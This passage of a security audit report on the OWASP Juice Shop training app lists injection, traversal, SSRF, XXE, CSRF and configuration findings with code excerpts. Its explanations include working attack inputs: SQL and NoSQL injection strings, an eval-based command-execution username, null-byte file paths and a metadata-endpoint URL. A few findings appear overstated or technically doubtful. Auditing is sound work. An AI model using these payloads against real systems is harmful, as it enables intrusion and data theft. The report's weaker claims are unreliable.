    if (user?.data[field as keyof typeof user.data] !== undefined) {
      baseUser[field] = user?.data[field as keyof typeof user.data]
    }
  }
}
```
- **Explanation**: The `fields` parameter is an unvalidated allow-all field picker over the user record: any caller with a valid session token can request `/rest/user/whoami?fields=password` (or any other sensitive column such as internal flags) and receive the stored (hashed) password in the JSON response. The explicit check at line 52 confirms `response.user.password` is reachable. Leakage of password hashes enables offline cracking/reuse attacks; there is no field whitelist or role check restricting which properties can be read.

## routes/dataErasure.ts

### [CRITICAL] Local File Read via user-controlled template `layout` parameter
- **File**: `routes/dataErasure.ts:103-118`
- **CWE**: CWE-98
- **Evidence**:
```
if (req.body.layout && utils.isChallengeEnabled(challenges.lfrChallenge)) {
  const filePath: string = path.resolve(req.body.layout).toLowerCase()
  const isForbiddenFile: boolean = (filePath.includes('ftp') || filePath.includes('ctf.key') || filePath.includes('encryptionkeys'))
  if (!isForbiddenFile) {
    res.render('dataErasureResult', {
      ...req.body,
      ...themeVars
    }, ...
```
- **Explanation**: The POST handler passes the attacker-controlled `req.body.layout` directly to `res.render` as the layout/template name. Express resolves template names relative to the views directory, so supplying a path such as `../../etc/passwd` (with an extension matching the configured view engine, e.g. `../../../../etc/passwd.html`) or any file inside the application makes the template engine load and evaluate arbitrary server files. The blacklist check is trivially bypassable (any sensitive file not containing `ftp`, `ctf.key`, or `encryptionkeys` can be read, and the check is case-mangled via `toLowerCase` only blocking those substrings). The rendered output (first 100 characters) is returned to the client, leaking file contents — including application source, configuration files with secrets, etc. This is a genuine local file read / arbitrary template inclusion.

### [MEDIUM] Reflected user input into template render context (potential SSTI/XSS)
- **File**: `routes/dataErasure.ts:107-109, 123-126`
- **CWE**: CWE-80
- **Evidence**:
```
res.render('dataErasureResult', {
  ...req.body,
  ...themeVars
})
```
- **Explanation**: The entire request body is spread into the template's render context unfiltered. If the `dataErasureResult` template outputs any of these variables (e.g. `email`, `securityAnswer`) unescaped, an attacker can inject script content via the POST body and achieve reflected XSS against themselves/session context on the data-erasure confirmation page. Additionally, in the LFR branch the rendered output is sent back verbatim (first 100 chars), so content read from arbitrary files is echoed to the client unencoded.

## routes/fileServer.ts

### [HIGH] Poison Null Byte bypasses file extension allowlist (arbitrary file disclosure)
- **File**: `routes/fileServer.ts:26-32`
- **CWE**: CWE-436 / CWE-22
- **Evidence**:
```
if (file && (endsWithAllowlistedFileType(file) || (file === 'incident-support.kdbx'))) {
  file = security.cutOffPoisonNullByte(file)
  ...
  res.sendFile(path.resolve('ftp/', file))
```
- **Explanation**: The extension allowlist (`.md`/`.pdf`) is checked on the raw parameter *before* `cutOffPoisonNullByte` strips everything after a null byte. A attacker requests e.g. `package.json.bak%00.md` (or `eastere.gg%00.md`, `coupons_2013.md.bak%00.md`): the check passes because of the trailing `.md`, then the null byte truncation yields the real filename, and `res.sendFile` serves a file the allowlist was supposed to block (source backups, KeePass-style secrets, internal docs). This is an intentional challenge mechanic in the code itself, but from an audit standpoint it is a genuine arbitrary-file-disclosure flaw. Additionally, on Windows hosts, backslashes are not rejected (only `/` is checked at line 17), so `..%5c..%5c<target>%00.md` also enables directory traversal outside the `ftp/` directory.

_No other vulnerabilities found._

## routes/fileUpload.ts

### [CRITICAL] Arbitrary file write via path traversal in ZIP extraction (Zip Slip)
- **File**: `routes/fileUpload.ts:30-35`
- **CWE**: CWE-22
- **Evidence**:
```
const fileName = entry.path
const absolutePath = path.resolve('uploads/complaints/' + fileName)
...
if (absolutePath.includes(path.resolve('.'))) {
  await pipeline(entry.stream(), fs.createWriteStream('uploads/complaints/' + fileName))
}
```
- **Explanation**: The entry name is joined unsanitized. A zip entry named `../uploads/../ftp/legal.md` — or more generally `../../foo` — yields an absolute path still containing the project root prefix, passing the `includes(path.resolve('.'))` check (which only blocks writes that resolve entirely outside the repo root, e.g. to system directories). An attacker can thus write files to any location inside the application directory (e.g. overwrite server files, drop files served statically), leading to code execution or content spoofing.

### [HIGH] XXE via XML file upload
- **File**: `routes/fileUpload.ts:78-81`
- **CWE**: CWE-611
- **Evidence**:
```
const data = file.buffer.toString()
const xmlString = await parseXmlString(data)
challengeUtils.solveIf(challenges.xxeFileDisclosureChallenge, () => { return (utils.matchesEtcPasswdFile(xmlString) || utils.matchesSystemIniFile(xmlString)) })
```
- **Explanation**: The parsed XML output is reflected back in the error message (line 83), and the code explicitly checks for `/etc/passwd` or `system.ini` content — indicating external entity resolution is enabled. An attacker uploads an XML file with a DTD referencing external entities (e.g. `file:///etc/passwd` or `http://internal-host/`), enabling local file disclosure and SSRF.

### [HIGH] Arbitrary code execution via unsafe YAML deserialization
- **File**: `routes/fileUpload.ts:114`
- **CWE**: CWE-502
- **Evidence**:
```
const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
- **Explanation**: `js-yaml`'s `load` only protects against the schema option used; the code runs YAML parsing inside a `vm` context, which is not a security sandbox. Depending on the js-yaml version/schema, crafted YAML exploiting prototype pollution or, more importantly, the fact that the parsed object is later serialized and reflected can be leveraged; additionally, a YAML bomb (billion laughs) is explicitly acknowledged via `yamlBombChallenge` and causes DoS despite the 2s timeout. The use of `vm.runInContext` for attacker-supplied data is a known-unsafe pattern (VM escapes are trivial), enabling arbitrary JS execution in the Node process.

### [MEDIUM] YAML bomb / decompression DoS
- **File**: `routes/fileUpload.ts:110-114`
- **CWE**: CWE-400
- **Evidence**:
```
const data = file.buffer.toString()
...
const yamlString = vm.runInContext('JSON.stringify(yaml.load(data))', sandbox, { timeout: 2000 })
```
- **Explanation**: A YAML alias bomb (billion laughs) expands to gigabytes during parsing/`JSON.stringify`. The 2-second `vm` timeout only aborts intermittently; CPU and memory exhaustion is possible from a tiny unauthenticated upload, degrading or crashing the service.

## routes/imageCaptcha.ts

### [HIGH] CAPTCHA verification bypass when no captcha exists
- **File**: `routes/imageCaptcha.ts:52`
- **CWE**: CWE-287 (Improper Authentication) / broken anti-automation control
- **Evidence**:
```ts
if (!captchas[0] || req.body.answer === captchas[0].answer) {
  next()
}
```
- **Explanation**: If the user has no recent captcha record (`!captchas[0]`), the middleware calls `next()`, i.e., verification passes. An attacker simply never requests a CAPTCHA (or waits for it to expire past the 300000 ms window) and submits any request without a valid answer, completely defeating the CAPTCHA protection against brute-force/automation.

### [HIGH] CAPTCHA answer disclosed in API response
- **File**: `routes/imageCaptcha.ts:31`
- **CWE**: CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```ts
res.json(imageCaptcha)
```
- **Explanation**: `imageCaptcha` includes the plaintext `answer` (line 26). A client (or bot) can read the answer from the JSON response, render the SVG only for humans, and submit the correct answer programmatically — rendering the CAPTCHA ineffective against automated abuse.

### [LOW] CAPTCHA reusable / not invalidated after successful verification
- **File**: `routes/imageCaptcha.ts:42-52`
- **CWE**: CWE-837 (Improper Enforcement of a Single, Unique Action)
- **Evidence**:
```ts
const captchas = await ImageCaptchaModel.findAll({
  limit: 1,
  ...
```
- **Explanation**: The solved captcha record is never deleted or marked consumed, so the same answer can be reused repeatedly for 5 minutes, allowing one manual solve to unlock unlimited automated requests during that window.

## routes/login.ts

### [CRITICAL] SQL Injection in login query allowing authentication bypass
- **File**: `routes/login.ts:34`
- **CWE**: CWE-89
- **Evidence**:
```
models.sequelize.query(`SELECT * FROM Users WHERE email = '${req.body.email || ''}' AND password = '${security.hash(req.body.password || '')}' AND deletedAt IS NULL`, { model: UserModel, plain: true })
```
- **Explanation**: `req.body.email` is concatenated directly into the raw SQL query without parameterization. An attacker can submit `email` such as `' OR deletedAt IS NULL -- ` (or `' OR '1'='1' -- `) to bypass the password condition entirely and log in as an arbitrary user (e.g. the admin account), gaining full control of that account including admin functionality.

## routes/metrics.ts

### [MEDIUM] Unauthenticated metrics endpoint exposes sensitive application and business data
- **File**: `routes/metrics.ts:84-94`
- **CWE**: CWE-200 (Exposure of Sensitive Information to an Unauthorized Actor)
- **Evidence**:
```ts
export function serveMetrics () {
  return async (req: Request, res: Response, next: NextFunction) => {
    challengeUtils.solveIf(challenges.exposedMetricsChallenge, () => { ... })
    res.set('Content-Type', register.contentType)
    res.end(await register.metrics())
  }
}
```
- **Explanation**: The `serveMetrics` handler performs no authentication or authorization check before dumping the full Prometheus registry. Any unauthenticated user who can reach this route receives internal operational data: total wallet balances of all users (`wallet_balance_total`), counts of users, orders, complaints, per-challenge solve status (revealing which challenges/security features are enabled), anti-cheat scores, and via `collectDefaultMetrics` detailed host/process internals (OS, Node version, heap/GC stats). Additionally the version gauge at line 101-104 discloses the exact application version (`${app}_version_info`), aiding targeted exploitation of known vulnerabilities. Prometheus `/metrics` endpoints should be bound to an internal interface or protected by auth/network controls; here it is served as a public Express route with the data being aggregated across all users.

Note: the update loop and metric registration code contain no injection or other flaws; the only exploitable weakness is the unauthenticated disclosure of the registry.

## routes/profileImageUrlUpload.ts

### [HIGH] Server-Side Request Forgery via user-controlled imageUrl
- **File**: `routes/profileImageUrlUpload.ts:24`
- **CWE**: CWE-918
- **Evidence**:
```ts
const url = req.body.imageUrl
...
const response = await fetch(url)
```
- **Explanation**: The server fetches an arbitrary URL supplied in the request body with no allowlist, scheme restriction, or IP validation. An attacker (any authenticated user) can make the server request internal resources — e.g. `http://localhost:3000/rest/...`, cloud metadata endpoints (`http://169.254.169.254/latest/meta-data/`), or internal admin services. The response body is not returned directly, but the fetched content is written to a publicly served path (`/assets/public/images/uploads/<id>.<ext>`), letting the attacker read internal responses through the uploaded "image" file. This is a full-read SSRF with impact on internal network confidentiality.

### [MEDIUM] Fetched content written to public web root without content/type validation
- **File**: `routes/profileImageUrlUpload.ts:29-30`
- **CWE**: CWE-434 (Unrestricted Upload of File with Dangerous Type)
- **Evidence**:
```ts
const ext = ['jpg', 'jpeg', 'png', 'svg', 'gif'].includes(...) ? ... : 'jpg'
const fileStream = fs.createWriteStream(`frontend/dist/frontend/assets/public/images/uploads/${loggedInUser.data.id}.${ext}`, { flags: 'w' })
await finished(Readable.fromWeb(response.body as any).pipe(fileStream))
```
- **Explanation**: Arbitrary content fetched from any attacker-controlled URL (including `file://` if the fetch implementation permits it, or any attacker server) is written directly into the web-served assets directory. The file is stored with an image extension but its actual content is never validated — for example, an attacker can store a `svg` containing script, which when served to other users can lead to stored XSS via the profile image (SVGs execute embedded JS when navigated to directly). Impact: stored content abuse / stored XSS via profile image.

## routes/redirect.ts

### [HIGH] Open Redirect via prefix-matching allowlist bypass
- **File**: `routes/redirect.ts:14-18`
- **CWE**: CWE-601
- **Evidence**:
```
const toUrl: string = query.to as string
if (security.isRedirectAllowed(toUrl)) {
  ...
  res.redirect(toUrl)
```
and the allowlist check pattern used in the file:
```
for (const allowedUrl of security.redirectAllowlist) {
  unintended = unintended && !toUrl.startsWith(allowedUrl)
}
```
- **Explanation**: The redirect target is taken directly from the attacker-controlled query parameter `?to=` and passed to `res.redirect()` after a validation that relies on the redirect allowlist. The allowlist semantics shown here (`toUrl.startsWith(allowedUrl)`) are prefix-based, so any URL that merely begins with an allowed domain passes, e.g. `https://juice-shop.herokuapp.com.attacker.io/` or `https://juice-shop...?next=https://evil.com`. An attacker crafts a link `https://victim.app/redirect?to=https://allowed-host.attacker.com/phish` and victims are redirected to a phishing site, enabling credential harvesting while the URL initially shows the trusted origin. Additionally, `toUrl` is unsafely interpolated into the error message at line 21 (`'Unrecognized target URL for redirect: ' + toUrl`), allowing attacker-controlled text into error output.

## routes/resetPassword.ts

### [MEDIUM] Timing attack on security answer comparison (non-constant-time equality check)
- **File**: `routes/resetPassword.ts:41`
- **CWE**: CWE-208 (Observable Timing Discrepancy)
- **Evidence**:
```
if ((data != null) && security.hmac(answer) === data.answer) {
```
- **Explanation**: The HMAC of the submitted answer is compared to the stored hash using JavaScript's `===`, which short-circuits at the first differing byte. An attacker repeatedly resetting a known victim's email can measure response-time differences byte-by-byte to recover the HMAC of the correct security answer offline-free, then answer the security question and take over the account. A constant-time comparison (e.g., `crypto.timingSafeEqual`) over fixed-length buffers should be used. (Note the answers are pre-hashed so lengths match, making the timing oracle exploitable.)

## routes/search.ts

### [CRITICAL] SQL Injection in product search
- **File**: `routes/search.ts:23`
- **CWE**: CWE-89
- **Evidence**:
```ts
models.sequelize.query(`SELECT * FROM Products WHERE ((name LIKE '%${criteria}%' OR description LIKE '%${criteria}%') AND deletedAt IS NULL) ORDER BY name`)
```
- **Explanation**: The user-supplied query parameter `q` is interpolated directly into a raw SQL string without parameterization or sanitization (the 200-char truncation does not prevent injection). An attacker can append SQL payloads via `/rest/products/search?q='))--` or, since SQLite with Sequelize supports stacked queries, inject e.g. `q=xyz')) UNION SELECT id,email,password,... FROM Users--` to dump all user records including email and (hashed) passwords, or modify/extract arbitrary data from the database. The challenge logic in the code itself confirms the Users table is exfiltratable through this endpoint. Impact: full data disclosure, potentially authentication bypass and database manipulation. Fix by using bind parameters: `sequelize.query('... LIKE :q ...', { replacements: { q: `%${criteria}%` } })`.

## routes/showProductReviews.ts

### [HIGH] NoSQL Injection via `$where` JavaScript string concatenation
- **File**: `routes/showProductReviews.ts:36`
- **CWE**: CWE-943
- **Evidence**:
```
db.reviewsCollection.find({ $where: 'this.product == ' + id }).then((reviews: Review[]) => {
```
- **Explanation**: The route parameter `id` is interpolated directly into a `$where` JavaScript expression evaluated server-side by MongoDB. An attacker can supply a crafted path segment (e.g. `1; sleep(2000)` or `'||true||''=='`) to execute arbitrary JavaScript in the MongoDB context. `$where` code can extract every document in the collection regardless of intended filtering (information disclosure), and the injected `sleep()` causes a synchronous, blocking busy-loop in the Node.js event loop (denial of service). The truncated/unparsed variant is still attacker-controlled input concatenated into executable JS, so the injection sink remains un-sanitized.

## routes/trackOrder.ts

### [HIGH] NoSQL injection via `$where` JavaScript injection
- **File**: `routes/trackOrder.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```
db.ordersCollection.find({ $where: `this.orderId === '${id}'` })
```
- **Explanation**: `id` is interpolated directly into a `$where` JavaScript expression. An attacker can supply a crafted `id` (e.g. `' || true || this.orderId==='`) to break out of the string comparison and inject arbitrary JavaScript evaluated server-side by MongoDB, returning all orders (broken access control / data exposure, as the `noSqlOrdersChallenge` indicates) or causing denial of service via expensive expressions. The sanitization on line 15 only applies when the XSS challenge is disabled, and even then merely strips characters — it does not quote or parameterize the `$where` expression, so injection with word characters and quotes remains feasible.

## routes/updateProductReviews.ts

### [HIGH] NoSQL injection in review update
- **File**: `routes/updateProductReviews.ts:18`
- **CWE**: CWE-943
- **Evidence**:
```
db.reviewsCollection.update(
  { _id: req.body.id },
  { $set: { message: req.body.message } },
  { multi: true }
)
```
- **Explanation**: `req.body.id` is user-controlled and used directly as a MongoDB query filter. By sending a JSON body such as `{"id": {"$ne": null}, "message": "hacked"}` together with `multi: true`, an attacker can update the `message` of every review in the collection (mass forgery/tampering of other users' reviews). Combined with the missing ownership check (no verification that the review belongs to the authenticated user, line 16–20), any authenticated user can also forge a specific review authored by someone else by supplying its `_id`.

## routes/updateUserProfile.ts

### [MEDIUM] Missing CSRF protection on profile update (state-changing endpoint lacks origin validation)
- **File**: `routes/updateUserProfile.ts:38-44`
- **CWE**: CWE-352
- **Evidence**:
```
      const savedUser = await user.update({ username: req.body.username })
      ...
      res.cookie('token', updatedToken)
      res.location(process.env.BASE_PATH + '/profile')
      res.redirect(process.env.BASE_PATH + '/profile')
```
- **Explanation**: The endpoint performs a state-changing update (`user.update`) based purely on the session cookie (`req.cookies.token`) with no CSRF token and no Origin/Referer validation. The only origin check in the file (lines 31-36) exists solely to score the CSRF challenge and does not block requests — any origin passes through to the update. Additionally, `res.cookie('token', updatedToken)` sets no `SameSite`, `HttpOnly`, or `Secure` attributes, so the session cookie defaults to `SameSite=Lax` with a cross-site POST via form submission still attaching it. An attacker can host a page that auto-submits a cross-site POST/GET to this endpoint and silently change a victim's username.

## routes/userProfile.ts

### [CRITICAL] Server-Side Template Injection / Arbitrary Code Execution via `eval()` of user-controlled username
- **File**: `routes/userProfile.ts:65`
- **CWE**: CWE-95 (Eval Injection) / CWE-1336 (SSTI)
- **Evidence**:
```ts
const code = username?.substring(2, username.length - 1)
...
username = eval(code) // eslint-disable-line no-eval
```
- **Explanation**: The username is attacker-controlled (self-registration). Any username matching `#{...}` causes the inner content to be passed to `eval()`, executing arbitrary JavaScript on the server (RCE). Additionally, the eval result is spliced directly into the pug template at line 73 before `pug.compile(template)` at line 90, so even without `eval` succeeding (line 67 only escapes quotes), template syntax such as `#{...}` injections could execute during compile — the `\\` escaping is insufficient and matches the classic Juice Shop SSTI chain. Exploit: register with username `#{global.process.mainModule.require('child_process').execSync('...')}` and load the profile page.

### [HIGH] Header/CSP Injection via user-controlled `profileImage`
- **File**: `routes/userProfile.ts:91`
- **CWE**: CWE-74 (Injection) / CWE-644
- **Evidence**:
```ts
const CSP = `img-src 'self' ${user?.profileImage}; script-src 'self' 'unsafe-eval'`
```
- **Explanation**: `profileImage` is user-supplied data interpolated unsanitized into the `Content-Security-Policy` header. An attacker can set `profileImage` to a value containing newlines or semicolons (e.g. `x; script-src * 'unsafe-inline'`) to weaken or replace the CSP directives of their profile page, enabling inline/remote script execution in the browser context when combined with the injected username content — a stored XSS vector.

## server.ts

### [HIGH] Hardcoded weak cookie signing secret
- **File**: `server.ts:319`
- **CWE**: CWE-798
- **Evidence**:
```
app.use(cookieParser('kekse'))
```
- **Explanation**: The cookie-parser signing secret is a trivially guessable hardcoded string. An attacker who knows it can forge signed cookies (e.g., the i18n `language` cookie or any HMAC-signed session cookies the app relies on), enabling authentication/authorization bypass and cookie tampering.

### [HIGH] Rate limiter bypass via spoofable `X-Forwarded-For` header
- **File**: `server.ts:372-377`
- **CWE**: CWE-770
- **Evidence**:
```
app.enable('trust proxy')
app.use('/rest/user/reset-password', rateLimit({
  windowMs: 5 * 60 * 1000,
  max: 100,
  keyGenerator ({ headers, ip }: { headers: any, ip: any }) { return headers['X-Forwarded-For'] ?? ip }
}))
```
- **Explanation**: `trust proxy` is enabled globally and the rate-limit key is taken from the client-controlled `X-Forwarded-For` header. An attacker brute-forcing the password-reset endpoint can send a different spoofed IP in each request, completely bypassing the 100-requests/5-minute limit and enabling unlimited password-reset token guessing / account lockout of other users.

### [HIGH] Missing authorization on product modification endpoint (broken access control)
- **File**: `server.ts:398-401`
- **CWE**: CWE-862
- **Evidence**:
```
/* Products: Only GET is allowed in order to view products */
app.post('/api/Products', security.isAuthorized())
// app.put('/api/Products/:id', security.isAuthorized())
app.delete('/api/Products/:id', security.denyAll())
```
- **Explanation**: The commented-out authorization check means `PUT /api/Products/:id` falls through to the auto-generated finale CRUD endpoint with no `isAuthorized()` guard. Any unauthenticated user can modify product data (name, price, description), e.g. setting a product's price to 0 or defacing product descriptions, an integrity impact on the whole shop.

### [HIGH] Permissive CORS allowing all origins
- **File**: `server.ts:183-184`
- **CWE**: CWE-942
- **Evidence**:
```
app.options('*', cors())
app.use(cors())
```
- **Explanation**: CORS is configured with default `cors()` settings, which reflect `Access-Control-Allow-Origin: *` for all requests. Any malicious website can therefore read responses from these APIs from a victim's browser context (e.g., responses containing user data returned to logged-in sessions, since `credentials` combined with wildcard is limited but data-bearing responses of authenticated endpoints with token-based auth in headers are readable from attacker pages that obtain the token, and unauthenticated public endpoints leak data cross-origin), facilitating cross-origin data exfiltration and CSRF-style interactions with state-changing endpoints that rely on cookies.

### [MEDIUM] XSS protections explicitly disabled
- **File**: `server.ts:189`
- **CWE**: CWE-79
- **Evidence**:
```
// app.use(helmet.xssFilter()); // = no protection from persisted XSS via RESTful API
```
- **Explanation**: The `X-XSS-Protection`/nosniff-related XSS mitigation is deliberately disabled. Combined with API responses that return user-controlled content (e.g., feedback, product descriptions, reviews), this removes a defense-in-depth layer, allowing persisted XSS payloads served through the REST API to execute in victims' browsers (reflected in same-origin Angular-rendered pages or legacy browser filter bypasses).

### [MEDIUM] Unauthenticated directory listing exposing sensitive internal files
- **File**: `server.ts:292-306`
- **CWE**: CWE-548
- **Evidence**:
```
app.use('/ftp', serveIndexMiddleware, serveIndex('ftp', { icons: true }))
app.use('/ftp(?!/quarantine)/:file', servePublicFiles())
...
app.use('/support/logs', serveIndexMiddleware, serveIndex('logs', { icons: true, view: 'details' }))
app.use('/support/logs/:file', serveLogFiles())
```
- **Explanation**: Directory browsing is enabled without authentication for `/ftp`, `/.well-known`, `/encryptionkeys`, and `/support/logs`. The FTP directory exposes purchase order PDFs and other "internal" documents, the logs directory exposes access logs (leaking URLs, IPs, session identifiers, and password-reset URLs with tokens), and `/encryptionkeys` exposes key material. Any remote attacker can enumerate and download all of these files.

### [MEDIUM] Unauthenticated order status tracking (IDOR / information disclosure)
- **File**: `server.ts:654`
- **CWE**: CWE-639
- **Evidence**:
```
app.get('/rest/track-order/:id', trackOrder())
```
- **Explanation**: The order-tracking endpoint has no `security.isAuthorized()` or `appendUserId()` middleware. Any unauthenticated user can query arbitrary order IDs and retrieve the customer's email address, product details, and order contents, enabling mass scraping of customer order data by iterating order IDs.

### [MEDIUM] Error handler leaks stack traces and framework version
- **File**: `server.ts:720` and `server.ts:770`
- **CWE**: CWE-209
- **Evidence**:
```
app.use(errorhandler())
...
errorhandler.title = `${config.get<string>('application.name')} (Express ${utils.version('express')})`
```
- **Explanation**: The `errorhandler` middleware is used unconditionally (not restricted to development), which renders full stack traces to end users on unhandled errors, leaking source file paths, library versions, and internal implementation details useful for further attacks.

### [LOW] Unauthenticated token-based JWT challenge verification on all requests
- **File**: `server.ts:383`
- **CWE**: CWE-287
- **Evidence**:
```
app.use(verify.jwtChallenges())
```
- **Explanation**: A global middleware parses and validates the JWT from the Authorization header on every route; forged or tampered tokens presented here are processed application-wide, and combined with the `/rest/user/authentication-details` endpoint leaking authentication data for authenticated users, weak JWT handling in this global path (e.g., accepting weakly signed or `none`-algorithm tokens in the verify implementation it delegates to) can lead to authentication bypass.
